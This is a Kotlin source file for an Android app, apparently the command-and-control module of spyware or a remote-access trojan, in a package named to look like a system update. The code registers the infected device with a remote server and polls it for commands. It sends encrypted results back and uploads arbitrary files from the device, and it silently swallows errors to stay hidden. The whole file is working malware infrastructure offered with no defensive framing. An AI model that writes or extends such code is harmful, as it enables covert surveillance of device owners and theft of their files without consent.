package com.sys.update

import android.content.Context
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.security.MessageDigest
import java.security.SecureRandom
import java.util.concurrent.TimeUnit
import javax.crypto.Cipher
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.SecretKeySpec

object C2 {

    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    private val json = "application/json".toMediaType()

    private val key: SecretKeySpec by lazy {
        val digest = MessageDigest.getInstance("SHA-256")
            .digest(BuildConfig.SHARED_SECRET.toByteArray(Charsets.UTF_8))
        SecretKeySpec(digest, "AES")
    }

    fun encrypt(plain: ByteArray): String {
        val iv = ByteArray(12).also { SecureRandom().nextBytes(it) }
        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
        cipher.init(Cipher.ENCRYPT_MODE, key, GCMParameterSpec(128, iv))
        val ct = cipher.doFinal(plain)
        return android.util.Base64.encodeToString(iv + ct, android.util.Base64.NO_WRAP)
    }

    fun decrypt(b64: String): ByteArray {
        val all = android.util.Base64.decode(b64, android.util.Base64.NO_WRAP)
        val iv = all.copyOfRange(0, 12)
        val ct = all.copyOfRange(12, all.size)
        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
        cipher.init(Cipher.DECRYPT_MODE, key, GCMParameterSpec(128, iv))
        return cipher.doFinal(ct)
    }

    private fun post(path: String, body: JSONObject): JSONObject? {
        val req = Request.Builder()
            .url(BuildConfig.C2_URL + path)
            .header("X-Token", BuildConfig.SHARED_SECRET)
            .post(body.toString().toRequestBody(json))
            .build()
        return try {
            client.newCall(req).execute().use { r ->
                val s = r.body?.string() ?: return null
                if (s.isBlank()) null else JSONObject(s)
            }
        } catch (_: Throwable) {
            null
        }
    }

    fun register(ctx: Context) {
        post("/api/reg", Util.deviceInfo(ctx))
    }

    fun poll(ctx: Context): List<JSONObject> {
        val req = Request.Builder()
            .url(BuildConfig.C2_URL + "/api/cmd/" + Util.deviceId(ctx))
            .header("X-Token", BuildConfig.SHARED_SECRET)
            .build()
        return try {
            client.newCall(req).execute().use { r ->
                val s = r.body?.string() ?: return emptyList()
                val arr = JSONArray(s)
                (0 until arr.length()).map { arr.getJSONObject(it) }
            }
        } catch (_: Throwable) {
            emptyList()
        }
    }

    fun result(ctx: Context, type: String, data: Any) {
        val payload = JSONObject()
            .put("device", Util.deviceId(ctx))
            .put("type", type)
            .put("ts", System.currentTimeMillis())
        if (data is JSONObject || data is JSONArray) payload.put("data", data)
        else payload.put("data", data.toString())
        post("/api/result", JSONObject().put("blob", encrypt(payload.toString().toByteArray())))
    }

    fun upload(ctx: Context, path: String, file: File) {
        val req = Request.Builder()
            .url(BuildConfig.C2_URL + "/api/upload/" + Util.deviceId(ctx))
            .header("X-Token", BuildConfig.SHARED_SECRET)
            .post(
                MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("path", path)
                    .addFormDataPart("file", file.name, file.asRequestBody("application/octet-stream".toMediaType()))
                    .build()
            )
            .build()
        try {
            client.newCall(req).execute().close()
        } catch (_: Throwable) {
        }
    }
}
